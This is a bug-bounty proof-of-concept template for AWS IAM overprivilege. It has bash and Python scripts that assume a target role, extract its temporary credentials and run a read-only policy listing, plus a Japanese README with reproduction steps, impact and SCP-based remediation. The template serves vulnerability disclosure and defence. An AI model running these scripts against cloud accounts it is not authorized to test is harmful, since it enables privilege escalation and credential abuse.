---
type: aws_iam_overprivilege
---

# AWS IAM Overprivilege PoC Template

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
# Vulnerability: {SOURCE_PRINCIPAL} can assume {TARGET_ROLE} → {IMPACT_ACTION}
set -euo pipefail

SOURCE_PROFILE="${SOURCE_PROFILE:-bb-hunter-source}"
TARGET_ROLE="{TARGET_ROLE_ARN}"
SESSION_NAME="bb-hunter-poc-$(date +%s)"

echo "=== Step 1: Source caller identity ==="
aws sts get-caller-identity --profile "${SOURCE_PROFILE}"

echo "=== Step 2: Static finding (PMapper) ==="
pmapper graph --account "$(aws sts get-caller-identity --profile "${SOURCE_PROFILE}" --query Account --output text)" \
  query "preset privesc {SOURCE_PRINCIPAL_ARN}" || true

echo "=== Step 3: Live assume-role ==="
CREDS=$(aws sts assume-role \
  --profile "${SOURCE_PROFILE}" \
  --role-arn "${TARGET_ROLE}" \
  --role-session-name "${SESSION_NAME}" \
  --query 'Credentials.[AccessKeyId,SecretAccessKey,SessionToken]' \
  --output text)
read -r AK SK ST <<<"${CREDS}"
test -n "${AK}" || { echo "[REFUTED] assume-role failed"; exit 1; }

echo "=== Step 4: Validate effective privileges ==="
AWS_ACCESS_KEY_ID="${AK}" AWS_SECRET_ACCESS_KEY="${SK}" AWS_SESSION_TOKEN="${ST}" \
  aws sts get-caller-identity

# Replace with the target's real impactful action — this is just a placeholder
AWS_ACCESS_KEY_ID="${AK}" AWS_SECRET_ACCESS_KEY="${SK}" AWS_SESSION_TOKEN="${ST}" \
  aws iam list-attached-role-policies --role-name "${TARGET_ROLE##*/}" || true

echo "[VULNERABLE] {SOURCE_PRINCIPAL} → {TARGET_ROLE} assume succeeded"
```

## poc.py

```python
#!/usr/bin/env python3
"""
{TITLE}
Generated: {TIMESTAMP}

Validates {SOURCE_PRINCIPAL_ARN} can assume {TARGET_ROLE_ARN}
and exercise privileged actions.
"""
import os
import sys

import boto3
from botocore.exceptions import ClientError

SOURCE_PROFILE = os.environ.get("SOURCE_PROFILE", "bb-hunter-source")
TARGET_ROLE_ARN = "{TARGET_ROLE_ARN}"


def main():
    sess = boto3.Session(profile_name=SOURCE_PROFILE)
    sts = sess.client("sts")
    src = sts.get_caller_identity()
    print(f"[+] Source: {src['Arn']}")

    try:
        creds = sts.assume_role(
            RoleArn=TARGET_ROLE_ARN,
            RoleSessionName="bb-hunter-poc",
        )["Credentials"]
    except ClientError as e:
        print(f"[REFUTED] assume-role failed: {e.response['Error']['Code']}")
        return 1

    print(f"[VULNERABLE] credentials obtained for {TARGET_ROLE_ARN}")
    privileged = boto3.Session(
        aws_access_key_id=creds["AccessKeyId"],
        aws_secret_access_key=creds["SecretAccessKey"],
        aws_session_token=creds["SessionToken"],
    )
    print(f"  caller: {privileged.client('sts').get_caller_identity()['Arn']}")

    # Demonstrate impact via a SAFE, READ-ONLY action.
    iam = privileged.client("iam")
    try:
        attached = iam.list_attached_role_policies(RoleName=TARGET_ROLE_ARN.split("/")[-1])
        print(f"  attached policies: {[p['PolicyName'] for p in attached['AttachedPolicies']]}")
    except ClientError as e:
        print(f"  list_attached_role_policies: {e.response['Error']['Code']}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

## burp.xml

AWS API は SigV4 署名済み HTTPS — Burp Repeater では再現不可。
`evidence/cloudtrail_AssumeRole.json` (CloudTrail event) を添付。

## README.md

```markdown
# {TITLE}

## Summary
プリンシパル `{SOURCE_PRINCIPAL}` が、信頼ポリシーの誤設定により
`{TARGET_ROLE}` を assume でき、結果として {IMPACT_DESCRIPTION}。

## Severity
{SEVERITY_BASED_ON_TARGET_ROLE_PERMISSIONS}

## Affected
- Source principal: {SOURCE_PRINCIPAL_ARN}
- Target role: {TARGET_ROLE_ARN}
- Account: {ACCOUNT_ID}

## Reproduction
1. ソース認証情報をプロファイル `bb-hunter-source` に設定
2. `bash poc.sh` を実行
3. PMapper が privesc 経路を表示
4. assume-role が成功し、effective policy を出力

## Evidence
- `evidence/pmapper_query.txt` — 静的監査の経路図
- `evidence/assume_role_response.json` — STS の応答 (SecretAccessKey は redact)
- `evidence/cloudtrail_event.json` — 該当 AssumeRole の CloudTrail event

## Impact
- {IMPACT_DESCRIPTION} (例: 全 S3 bucket への read/write、Lambda 関数の改ざん、
  別アカウントへの cross-account pivot)

## Remediation
1. **信頼ポリシーの principal を最小化**
   - `Principal: "*"` を **絶対に避け**、必要最小の AWS account / role / service へ
   - `Condition` に `aws:SourceArn`, `aws:SourceAccount`, `sts:ExternalId`, `aws:MultiFactorAuthPresent` を必須化
2. **iam:PassRole** を `Resource: <specific_role_arn>` で絞る (ワイルドカード禁止)
3. SCP で sts:AssumeRole の対象を組織アカウントに限定
   ```json
   {
     "Effect": "Deny",
     "Action": "sts:AssumeRole",
     "Resource": "*",
     "Condition": {"StringNotEqualsIfExists": {"aws:ResourceAccount": ["<allowed_ids>"]}}
   }
   ```
4. AccessAnalyzer の external-access findings を継続監視
5. Permission boundary を設定して privilege escalation primitives (lambda:CreateFunction +
   iam:PassRole, glue:CreateDevEndpoint 等) を実質的に封じる

## References
- "AWS IAM Privilege Escalation Methods" (Rhino Security Labs)
- AWS PMapper ドキュメント
- AWS Well-Architected Security Pillar: SEC03-BP02
```
